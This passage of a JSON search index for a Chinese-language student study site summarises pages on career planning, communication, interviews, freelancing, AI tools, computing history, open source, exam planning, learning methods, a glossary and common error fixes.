  "k": " 职业规划 不是\"我要成为大佬\"，是 \"三年后我能做什么\"。 一、三条常见路线 路线 特点 适合 技术深度 某一领域做到专家 喜欢钻研 技术广度 什么都懂一点，能做方案 喜欢沟通 转管理 带团队、控进度 组织能力强 没有高低，只有适不适合。 二、前三年怎么走 第 1 年：能独立完成分配的任务 第 2 年：能负责一个模块 / 一个小项目 第 3 年：能设计方案、带新人 ::: tip 最关键的是第 1 年 把一件事做到\"别人放心交给你\"。 这比学十个框架重要。 ::: 三、技术栈怎么选 方向 核心技能 前端 HTML/CSS/JS → 框架 → 工程化 → 性能 后端 语言 → 数据库 → 接口 → 部署 → 架构 测试 用例设计 → 自动化 → 性能 运维 Linux → 网络 → 容器 → 监控 安全 网络基础 → 漏洞原理 → 工具 先深一门，再广一门。 四、每年该有的东西 年 产出 第 1 年 2~3 个能讲清楚的项目 第 2 年 一个完整上线的项目 第 3 年 一个别人在用的东西（工具/组件/文档） 五、学习的复利 每天 1 小时 × 300 天 = 300 小时/年 三年 = 900 小时 ≈ 一个方向入门到熟练 关键不是强度，是不停。 六、避开的坑 坑 说明 追新技术 每年都有新框架，基础不变 只学不用 不动手等于没学 收藏即学会 收藏夹里的东西不会自己进脑子 比较焦虑"
 },
 {
  "t": "沟通与表达",
  "s": "求职与成长 · 先说结论、汇报、拒绝、向上沟通",
  "u": "pages/153-comm.html",
  "k": " 沟通与表达 技术再好， 说不清楚也白搭。 一、先说结论 金字塔原则 ： 结论 → 理由1、理由2、理由3 → 细节 例： ❌ \"我先说下背景……（5 分钟）……所以我觉得可能要延期\" ✅ \"这个功能要延期两天。原因有两个：接口没通、UI 还在改。 需要你决定：是先上线不带这个功能，还是等两天？\" 二、汇报的三段式 段 内容 进展 做完了什么 问题 卡在哪、需要什么 计划 接下来做什么 ::: tip 别只说\"在做了\" 领导最想知道的是： 能不能按时交付，有没有风险。 主动说风险，比最后爆雷强。 ::: 三、提问题的技巧 1. 我想做什么 2. 我做了什么 3. 出现什么（报错原文） 4. 我猜是什么原因 这一套对老师、同事、AI 都有效。 四、拒绝的方式 场景 说法 时间不够 \"这周排满了，下周一可以吗\" 不合理需求 \"这个能做，但会影响X，要不要先确认优先级\" 不想做 \"这部分不是我负责，可以问下 XX\" 给替代方案，比直接说\"不\"好。 五、吵架怎么收场 1. 先听完，别打断 2. 复述对方的点（\"你的意思是……对吧\"） 3. 找共识（\"我们都希望按时上线\"） 4. 谈具体方案，不谈态度 ::: warn 群里别吵 文字没有语气，越说越僵。 约个 10 分钟语音，效率高十倍。 ::: 六、写消息的规矩 场景 做法 工作群 说清楚背景 + 要谁做什么 + 什么时候 私聊问人 一次"
 },
 {
  "t": "演讲与答辩",
  "s": "求职与成长 · 开场、结构、答不上来怎么办",
  "u": "pages/197-presentation.html",
  "k": " 演讲与答辩 做过的东西， 讲不出来等于没做。 一、三句话开场 1. 我是谁（一句） 2. 我要讲什么（一句） 3. 为什么值得听（一句） 例： 我是张三，计算机应用技术专业。 今天汇报我的课程设计：学生成绩管理系统。 主要讲三个部分：做了什么、怎么做的、遇到的问题。 30 秒进入正题，别铺垫太久。 二、结构 总：一句话结论 分：三点 总：重申结论 + 下一步 \"讲三点\"是最稳的结构。 三、PPT 怎么配合 一页一个观点 字少，图多 字号 ≥ 24 不用动画炫技 PPT 是辅助，不是讲稿。 四、答辩的套路 老师会问什么 ： 类型 例子 为什么这么做 为什么用 Vue 不用原生 有没有考虑过别的方案 对比过哪些 难点在哪 你遇到最难的问题 如果扩展怎么做 加个功能怎么改 这个技术原理 讲讲响应式怎么实现 提前准备这五类答案。 五、不会的怎么答 ❌ 沉默 / 硬编 ✅ \"这部分我还没深入研究，我的理解是……回去我再确认\" 诚实 + 给出你的思路，比瞎编好。 六、演示环节 □ 提前跑通一遍 □ 准备好假数据（别现场录数据） □ 网络断了怎么办（准备截图/录屏） □ 别现场改代码 ::: warn 演示是最容易翻车的 一定要提前演练三遍。 现场用你演示过的那台机器、那个浏览器。 ::: 七、控场技巧 问题 解法 紧张 提前讲三遍，第一句背熟 忘词 每页只写关键词 语速快 每句说完停一秒 超"
 },
 {
  "t": "技术面试准备",
  "s": "求职与成长 · 必背题、STAR、反问",
  "u": "pages/198-interview.html",
  "k": " 技术面试准备 面试不是考试， 是双向了解。 ::: tip 前置知识 先看 [求职与简历](51 career.html)。 ::: 一、面试流程 投简历 → 笔试/测评 → 技术一面 → 技术二面 → HR 面 → offer 一面考基础，二面考深度和项目。 二、必背基础 方向 高频题 网络 TCP 三次握手、HTTP 状态码、HTTPS 过程 前端 盒模型、flex、闭包、事件循环、Vue 响应式 后端 索引、事务、缓存、RESTful 数据库 索引原理、慢查询优化、隔离级别 通用 你项目里最难的问题 三、项目怎么讲 用 STAR 结构 ： Situation 背景：做了什么项目 Task 任务：你负责什么 Action 行动：怎么做的 Result 结果：有什么数据 例： 背景：学校成绩查询系统，3000 多学生用。 任务：我负责前端和接口对接。 行动：用 Vue3 + Element Plus，封装了请求拦截器统一处理 token 和错误， 路由懒加载减小首屏体积。 结果：首屏从 3.2s 降到 1.1s，用户反馈查询快了很多。 ::: tip 一定要有数字 \"快了很多\"没有说服力。 \"从 3.2s 到 1.1s\"才叫结果。 ::: 四、被问到不会的 ❌ 沉默 ❌ 硬编 ✅ \"这块我了解得不深，我的思路是……\" ✅ \"没接触过，但我猜应该是……\" 考察的是思维，不是背答案"
 },
 {
  "t": "做项目与接单",
  "s": "求职与成长 · 作品、报价、防骗、交付",
  "u": "pages/199-side-project.html",
  "k": " 做项目与接单 有作品， 比有证书更能说明问题。 一、先做自己的项目 三个方向 ： 方向 例子 解决自己的问题 课程表、记账、学习打卡 仿写 仿一个常见网站 工具 批量重命名、格式转换 ::: tip 先从\"自己会用\"的开始 你会真的去用，才能发现真问题。 自己都不用的东西，很难做好。 ::: 二、一个好的作品长什么样 □ 能访问（部署上线） □ 有 README（是什么、怎么跑、截图） □ 有真实数据或明显可用的功能 □ 代码整洁 □ 有 1~2 个技术亮点 三、接单入门（了解） 渠道 说明 熟人介绍 最可靠 校园群/论坛 小项目多 外包平台 竞争激烈，注意防骗 开源社区 积累口碑 ::: danger 防骗三条 ① 先付定金 （至少 30%） ② 分期交付 （做完一部分给一部分） ③ 不接\"先做后付\"和\"改到满意为止\" ::: 四、报价怎么算 报价 = 工时 × 时薪 × 风险系数 学生/新手：50~100 元/小时 简单静态页：500~2000 带后台的管理系统：3000~10000 先报区间，再细化。 五、需求怎么谈 1. 要做什么（功能清单） 2. 不要做什么（边界） 3. 交付形式（源码/部署/文档） 4. 时间节点 5. 修改次数（比如免费改 2 次） ::: warn 需求不清 = 无限返工 一定要写下来，双方确认。 口头说的\"顺便加个功能\"，最后会变成十个。 ::"
 },
 {
  "t": "AI 工具清单",
  "s": "拓展 · 能干什么、用在哪、底线",
  "u": "pages/94-ai-tools.html",
  "k": " AI 工具清单 不是\"用不用\"，是 \"用在哪\"。 一、按用途分类 用途 工具 对话 / 答疑 DeepSeek、通义千问、Kimi、豆包 写代码 GitHub Copilot、Cursor、通义灵码 写文档 上述对话模型直接写 图像生成 即梦、Midjourney、Stable Diffusion 语音转文字 讯飞听见、剪映 翻译 DeepL、沉浸式翻译 PPT Gamma、WPS AI 表格处理 通义千问（支持上传 Excel） 二、怎么用得好 技巧 说明 给背景 不说清背景，它只能猜 给约束 技术栈、字数、格式 分步骤 \"先说思路，再给代码\" 要验证 \"给出测试用例\" 让它自查 \"检查刚才的答案有没有错\" 三、它擅长什么 场景 效果 解释概念 ★★★★★ 解释报错 ★★★★★ 写样板代码 ★★★★ 总结长文 ★★★★ 翻译 ★★★★ 从零设计系统 ★★★ 四、它不擅长什么 ::: warn 三个硬伤 ① 会编造 （不存在的函数、API） ② 知识有截止日期 ③ 不懂你没说出口的需求 ::: 所以：看不懂的代码不要用。 五、几个实用场景 ① 解释报错 我遇到这个报错：<粘贴原文 代码是：<相关几行 请解释原因并给出修改方案。 ② 读别人的代码 请逐行解释这段代码在做什么，特别说明第 12 行为什么这么写。 ③ 学新东西 我是零基础，请用生活化的比喻解释「什么是闭包」， 再给一个"
 },
 {
  "t": "计算机简史",
  "s": "拓展 · 图灵、冯诺依曼、摩尔定律",
  "u": "pages/98-history.html",
  "k": " 计算机简史 知道来路， 才知道现在的东西为什么长这样。 一、几个关键人物 人物 贡献 图灵 提出\"图灵机\"，计算的理论基础 冯·诺依曼 存储程序思想（程序和数据放一起） 香农 信息论，用 0/1 表示一切 巴贝奇 差分机（机械计算机） 阿达·洛芙莱斯 第一个程序员 ::: tip 图灵测试 \"如果机器的回答让人分不出是人是机器，它就具有智能。\" 现在的 AI 就是在挑战这个。 ::: 二、关键时间点 年代 事件 1946 ENIAC，第一台通用电子计算机（30 吨） 1950s 晶体管取代电子管 1960s 集成电路，操作系统出现 1970s 个人电脑萌芽，C 语言诞生 1980s IBM PC、MS DOS、Windows 1990s 互联网普及、Linux 诞生 2000s 移动互联网、云计算 2010s 深度学习爆发 2020s 大模型、AI 编程 三、摩尔定律 每 18~24 个月，同样价格的芯片性能翻一倍。 它推动了 50 年的技术进步，现在开始放缓。 四、几个\"为什么\" 为什么用二进制？ 电路只有通/断两种状态，最可靠。 为什么 C 语言还活着？ 因为操作系统要用它写，底层的东西离不开。 为什么 Linux 能赢？ 开源 + 免费 + 谁都能改。 为什么 Windows 能统治桌面？ 因为软件生态。 五、中文世界的几个节点 时间 事件 1980s 汉字输入法难题（五笔"
 },
 {
  "t": "开源文化",
  "s": "拓展 · 协议、贡献、社区",
  "u": "pages/99-opensource.html",
  "k": " 开源文化 你用的每一样东西， 背后都有免费贡献的人。 一、开源是什么 源代码公开，任何人可以查看、使用、修改、分发。 不是开源 是开源 免费软件（可能没源码） 源码可见 试用版 无限制使用 \"个人免费商用收费\" 看协议 二、常见协议（再看一遍） 协议 商用 改了要开源 MIT ✅ ❌ Apache 2.0 ✅ ❌ GPL ✅ ✅ AGPL ✅ ✅（含网络服务） 无协议 ❌ — ::: warn 用别人代码前先看协议 公司的项目用了 GPL 代码又不开源，是 法律风险 。 ::: 三、开源项目怎么运转 作者发起 → 用户提 Issue → 贡献者提 PR → 维护者 review 合并 → 版本发布 → 社区使用 四、我能贡献什么 贡献 门槛 修错别字、改文档 极低 翻译成中文 低 报 bug（带复现步骤） 低 修小 bug 中 加功能 高 ::: tip 第一个 PR 建议 从文档开始 。改一个错字也能被合并，而且能熟悉流程。 ::: 五、为什么要参与 好处 说明 学习 看高手的代码怎么写的 履历 GitHub 上有真实贡献 人脉 认识同领域的人 成就感 你写的东西被全世界用 六、开源不等于免费劳动 维护者也是人。 没人有义务 24 小时回答你的问题。 ::: warn 提问前的三件事 1. 看过 README 和文档吗 2. 搜过 Issues 吗 3. 用最小复现试过吗 ::"
 },
 {
  "t": "未来技术",
  "s": "拓展 · 云原生、AI、边缘计算",
  "u": "pages/101-future.html",
  "k": " 未来技术 不是预测，是 知道风往哪吹。 一、云原生 把应用打成容器，跑在云上，自动扩缩容。 词 意思 Docker 打包 Kubernetes (K8s) 编排（管一堆容器） 微服务 拆成很多小服务 Serverless 不用管服务器 现在大部分公司都在这条路上。 二、AI 与编程 变化 说明 代码补全 Copilot / 通义灵码 自然语言编程 \"帮我写一个…\" 代码审查 AI 先过一遍 测试生成 自动写测试 ::: tip 会变成什么样 \"会写代码\"的门槛在降低，\"会解决问题\"的价值在升高。 基础还是基础——不懂原理，看不懂 AI 给的代码。 ::: 三、大模型 概念 意思 LLM 大语言模型 Prompt 你给它的指令 RAG 先查资料再回答 微调 用你的数据训练 应用层的机会很多 （把模型接到具体场景）。 四、边缘计算 把计算放到离用户近的地方。 CDN 是雏形 5G + 边缘节点 延迟更低（自动驾驶、工业控制） 五、隐私计算 数据不离开本地也能计算： 联邦学习 差分隐私 可信执行环境（TEE） 六、国产化 领域 现状 CPU 龙芯、鲲鹏、飞腾 操作系统 麒麟、统信 UOS 数据库 达梦、OceanBase、TiDB 中间件 东方通 信创产业在扩张，相关岗位在增加。 七、给普通人的建议 ::: tip 三条 ① 基础不会过时 （网络、操作系统、数据结构） ② 会用一个 A"
 },
 {
  "t": "30 天备考计划",
  "s": "学习与计划 · 两门课，一个月，每天三小时",
  "u": "pages/26-plan.html",
  "k": " 30 天备考计划 两门课： Vue（上机）+ 路由交换技术 。每天 3 小时。 ::: tip 这不是考证资料 这一篇是 给你自己两门课排的学习计划 （Vue 上机 + 路由交换）， 不是证书考试的知识点。要查知识点，去左侧对应分类。 ::: 每天怎么分配 时段 时长 做什么 第一段 20 分钟 回顾昨天：翻笔记，把昨天的代码自己敲一遍 第二段 70 分钟 Vue 新内容 + 立刻动手 第三段 70 分钟 路由交换新内容 + 立刻动手 收尾 20 分钟 写 3 行今天学了什么 ::: tip 最重要的一条 每一段都必须 动手 。只看不写，第二天忘一半。 ::: 四周节奏 周 Vue 路由交换 第 1 周 模板、响应式、事件、列表 网络基础、IP、子网 第 2 周 组件、生命周期 交换机、VLAN、STP 第 3 周 路由、axios、状态 静态路由、RIP、OSPF 第 4 周 综合项目 + 真题 ACL、NAT、DHCP、综合实验 D29–30 全真模拟 全真模拟 七天速览 D1 Vue 是什么 / 网络是什么 D2 模板语法 / OSI 七层 D3 ref 与 reactive / IP 地址 D4 v if / 子网掩码 D5 v for / 子网划分 D6 事件绑定 / TCP 与 UDP D7 computed / 第一周复盘 D8 watch / 交换机原理 D9 组"
 },
 {
  "t": "学习方法",
  "s": "学习与计划 · 卡在「没思路」怎么办",
  "u": "pages/27-method.html",
  "k": " 学习方法 「跟着敲会，自己写就没思路」——这是几乎所有人都会撞的墙。 这不是你笨 它叫 教程依赖 ： 跟着敲是 复制 自己写是 设计 两种是完全不同的能力，中间的沟没人平滑走过。 ::: tip 为什么会这样 以前的题目小（输入两个数算平均值），现在题目大（完整程序、多个功能串联）—— 超出了工作记忆的容量 。 ::: 五件真有用的事 1. 别从零写，从「改」开始 回到老师那份代码，只改一个地方：换变量、改条件、换数据源。 改着改着你会开始问「为什么这里这么写」—— 思路就是这么长出来的。 2. 先用中文写注释，再写代码 1. 让用户输入文件夹路径 2. 找出所有 .jpg 3. 按时间排序 4. 改名为 001.jpg 先把「做什么」写清楚，再想「怎么做」。 3. 最小可运行版本 写三行跑通，再加五行跑通。 每一小步都必须能跑。 4. 看完教程立刻关掉，凭记忆重写 抄一遍不等于会， 回想一遍才等于会 。 5. 读代码也算练习 每天读一段看不懂的代码，逐行写注释翻译成人话。 关于「思路」 思路不是天赋，是 模式库 。 见过的写法越多，遇到新问题冒出来的选项就越多。 你现在是抽屉还空着的阶段，空着是正常的。 别人出题这个方法可行吗 可行，而且最接近真实工作。但要加三道闸： 1. 卡 30 分钟再问 ，问的时候带三样：试了什么、报错原文、猜的原因 2. 做完重写一遍 ，不看原代码 3"
 },
 {
  "t": "高效学习法",
  "s": "学习与计划 · 费曼、间隔重复、项目驱动",
  "u": "pages/196-learning.html",
  "k": " 高效学习法 同样的时间， 方法不同差好几倍。 一、四个认知误区 误区 真相 看懂了 = 学会了 能讲出来 + 能动手才算 学习时间越长越好 专注 1 小时 摸鱼 3 小时 收藏了 = 掌握了 收藏夹不会自己进脑子 从头学到尾 按需学更快 二、费曼技巧 1. 选一个概念 2. 用最简单的语言讲给外行听 3. 卡住的地方 = 没懂的地方 4. 回去补，再讲一遍 检验标准：能不能给完全不懂的人讲明白。 三、间隔重复 第 1 天：学 第 1 天晚：复习 第 3 天：复习 第 7 天：复习 第 15 天：复习 遗忘曲线不是敌人，是规律。 工具：Anki、Obsidian 插件。 四、主动回忆 ❌ 反复看笔记 ✅ 合上笔记，默写要点 回忆时的\"卡住感\"，才是真的在记。 五、实践优先 看教程 30% + 动手 70% 每学一个概念，立刻写点东西。 ::: tip 一个小目标 看完一篇文章， 改一处自己的代码，或者写三行总结。 比看完十篇有用。 ::: 六、项目驱动 我要做一个课程表 App → 需要 Vue → 学 Vue → 需要存储 → 学 localStorage → 需要部署 → 学 GitHub Pages 有目标的学习，记得牢、有成就感。 七、提问时怎么学得快 1. 先把报错读一遍 2. 搜一遍（5 分钟） 3. 试一次最小复现 4. 再问，并带上试过什么 自己排查过的问题，记住的"
 },
 {
  "t": "术语表",
  "s": "参考 · 所有看不懂的词都在这",
  "u": "pages/28-glossary.html",
  "k": " 术语表 所有看不懂的词，都在这。 按拼音顺序排。 A–F 术语 解释 ACL 访问控制列表，规定「谁能访问谁」 API / 接口 程序之间说话的方式，通常是一个网址，返回数据 CSS 管网页「长什么样」的语言 DHCP 自动给设备分配 IP 地址的服务 Docker 容器工具，把程序和环境打包在一起 emit Vue 里子组件通知父组件的机制 G–L 术语 解释 GNOME 一种桌面环境，Ubuntu 默认 HTML 管网页「有什么」的语言 IP 地址 一台设备在网络里的门牌号 JavaScript 管网页「能干什么」的语言 JSON 一种数据格式，前后端传数据常用 Linux 一个开源的操作系统内核，衍生出很多发行版 LTS Long Term Support，长期支持版 M–S 术语 解释 MAC 地址 网卡的物理地址，出厂固定 MySQL 最常用的关系型数据库 NAT 网络地址转换，内网多台电脑共用一个公网 IP OSI 把网络分成七层的参考模型 props Vue 里父组件给子组件传值的机制 ref Vue 里定义响应式变量的方法 root Linux 的最高权限用户 RIP 一种距离矢量动态路由协议 router 路由器 / Vue 的路由 shell 终端里解释你命令的程序 slot Vue 的插槽，让组件能装内容 SQL 操作数据库的语言 SSH 远程登录服务器的协"
 },
 {
  "t": "常见报错速查",
  "s": "参考 · 红了先查这里",
  "u": "pages/29-trouble.html",
  "k": " 常见报错速查 红了先查这里。 按场景分。 终端 / Linux 现象 原因 怎么办 command not found 没这个程序 拼错了，或没装 Permission denied 没权限 加 sudo ，或 chmod +x No such file or directory 路径不对 ls 看看在不在 Ctrl+V 打出 ^V 终端里 Ctrl+V 不是粘贴 用 Ctrl+Shift+V 命令执行完没输出 沉默即成功 正常，用 echo $? 确认 虚拟机 / 远程桌面 现象 原因 怎么办 无法连接到远程计算机 WSL 睡了 / 服务没起 双击「打开小蓝桌面」唤醒 会话已结束 连接断了，服务还在 重连即可，会话会接回来 User does not exist, or could not be authenticated 用户名或密码错 检查大小写、确认是哪台的密码 Cannot lock the hard disk 有残留锁文件 删 .lck 界面是英文 语言没生效 改 /etc/default/locale 后重登 黑屏只有鼠标 桌面环境没画出来 强制 X11（本项目已修好） Docker 现象 原因 怎么办 提到 registry 1.docker.io 且 refused Docker Hub 连不上 配镜像加速器 port is already allocated "
 },
 {
  "t": "使用指南与总索引",
  "s": "参考 · 按目的找、怎么加内容",
  "u": "pages/200-guide.html",
  "k": " 使用指南与总索引 200 篇， 怎么用才不迷路。 一、三种入口 入口 适合 分类导航 （侧栏橙色按钮） 按大类浏览 搜索框 （按 / 聚焦） 知道关键词 上一篇/下一篇 顺序阅读 二、按目的找 我要考试 网络与路由交换 → 网络基础 → 子网划分 → STP → OSPF → ACL/NAT/DHCP → Packet Tracer 综合实验 Vue → 网页三件套 → Vue 是什么 → 模板 → 事件 → 组件 → 路由 我要修电脑 生活与硬件 → Windows 系统维护 → 电脑维修基础 → 磁盘与文件系统 我要做网站 网页与前端 → HTML/CSS → JavaScript → Vue → 工程化 → 部署实战 后端与数据 → API 设计 → 后端入门 → 数据库设计 我要找工作 求职与成长 → 简历 → 面试 → 沟通 编程世界 → 调试 → 代码规范 → 测试 我要生活更顺 生活与硬件 → 数字生活 → 文件管理 → 租房 → 家电 → 健康 三、学习路径建议 ::: tip 不是唯一路线 下面只是参考，按需跳读。 本站是知识库，不是课程。 ::: 阶段 内容 打基础 计算机基础 + 终端 + 网络基础 能写代码 网页三件套 + Vue + Git 能上项目 工程化 + 后端 + 数据库 + 部署 能上班 调试 + 测试 + 文档 + 协作 生活质量 办公 + "
 }
];
